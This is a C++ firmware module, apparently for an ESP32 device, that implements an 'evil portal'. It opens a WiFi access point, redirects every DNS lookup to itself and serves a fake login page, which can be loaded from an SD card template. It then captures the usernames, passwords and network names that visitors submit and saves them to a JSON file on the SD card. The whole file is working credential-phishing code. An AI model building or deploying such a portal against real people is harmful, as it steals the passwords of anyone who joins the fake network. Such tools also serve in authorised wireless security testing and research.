#include "EvilPortal.h"
#include "core/ConfigManager.h"
#include <SD_MMC.h>
#include <WiFi.h>
#include <DNSServer.h>
#include <ESPAsyncWebServer.h>

static DNSServer dnsServer;
static AsyncWebServer* webServer = nullptr;
static String portal_ssid = "SENTINEL-LAB";
static bool portal_active = false;
static std::vector<PortalCred> credentials;
static String portal_html;      // template HTML carregado do SD (setTemplate)

static const char* DEFAULT_FORM =
    "<html><body><h1>LAB PORTAL</h1>"
    "<form method='POST'>User:<input name='u'><br>Pass:<input name='p'><br>"
    "<input type='submit'></form></body></html>";

static String formParam(AsyncWebServerRequest* r, const char* const* names) {
    for (int i = 0; names[i]; i++)
        if (r->hasParam(names[i], true)) return r->getParam(names[i], true)->value();
    return String();
}

void EvilPortal::init() {
    portal_active = false;
    credentials.clear();
    Serial.println("[EvilPortal] Modulo inicializado");
}

void EvilPortal::begin(const char* ssid) {
    portal_ssid = ssid;
    WiFi.mode(WIFI_AP);
    WiFi.softAP(ssid);
    dnsServer.start(53, "*", WiFi.softAPIP());

    webServer = new AsyncWebServer(80);
    webServer->on("/", HTTP_GET, [](AsyncWebServerRequest *request) {
        request->send(200, "text/html",
                      portal_html.length() ? portal_html : String(DEFAULT_FORM));
    });
    webServer->on("/", HTTP_POST, [](AsyncWebServerRequest *request) {
        static const char* const USER_KEYS[] = {"u", "user", "username", "email", nullptr};
        static const char* const PASS_KEYS[] = {"p", "pass", "password", "passwd", nullptr};
        static const char* const SSID_KEYS[] = {"ssid", "network", nullptr};
        String u = formParam(request, USER_KEYS);
        String p = formParam(request, PASS_KEYS);
        String s = formParam(request, SSID_KEYS);
        if (u.length() || p.length()) {
            EvilPortal::addCredential(u.c_str(), p.c_str());
            Serial.printf("[EvilPortal] credencial capturada (rede: %s)\n",
                          s.length() ? s.c_str() : "-");
        }
        request->send(200, "text/html",
                      portal_html.length() ? portal_html : String("<html><body><h1>Obrigado</h1></body></html>"));
    });
    webServer->begin();
    portal_active = true;
    Serial.printf("[EvilPortal] Portal ativo: %s\n", ssid);
}

void EvilPortal::stop() {
    if (webServer) { webServer->end(); delete webServer; webServer = nullptr; }
    dnsServer.stop();
    WiFi.softAPdisconnect(true);
    portal_active = false;
    Serial.println("[EvilPortal] Portal parado");
}

void EvilPortal::loop() {
    if (portal_active) dnsServer.processNextRequest();
}

bool EvilPortal::isActive() { return portal_active; }

void EvilPortal::setTemplate(const char* path) {
    portal_html = "";
    if (!path || !path[0]) {
        Serial.println("[EvilPortal] template vazio (usando formulario padrao)");
        return;
    }
    if (!SD_MMC.begin("/sd", true)) {
        Serial.println("[EvilPortal] SD indisponivel: usando formulario padrao");
        return;
    }
    File f = SD_MMC.open(path);
    if (!f) {
        Serial.printf("[EvilPortal] template ausente: %s (usando padrao)\n", path);
        return;
    }
    portal_html = f.readString();
    f.close();
    Serial.printf("[EvilPortal] template %s carregado (%u bytes)\n",
                  path, (unsigned)portal_html.length());
}

void EvilPortal::addCredential(const char* user, const char* pass) {
    PortalCred c;
    c.username = user;
    c.password = pass;
    c.time = millis();
    credentials.push_back(c);
    saveCredentials();
    Serial.printf("[EvilPortal] Credencial: %s\n", user);
}

int EvilPortal::getCredentialCount() { return credentials.size(); }

bool EvilPortal::saveCredentials() {
    if (!SD_MMC.begin("/sd", true)) return false;
    File f = SD_MMC.open("/portal_creds.json", FILE_WRITE);
    if (!f) return false;
    f.print("[");
    for (size_t i = 0; i < credentials.size(); i++) {
        if (i > 0) f.print(",");
        char buf[256];
        snprintf(buf, sizeof(buf), "{\"u\":\"%s\",\"p\":\"%s\"}",
                 credentials[i].username.c_str(), credentials[i].password.c_str());
        f.print(buf);
    }
    f.print("]");
    f.close();
    return true;
}
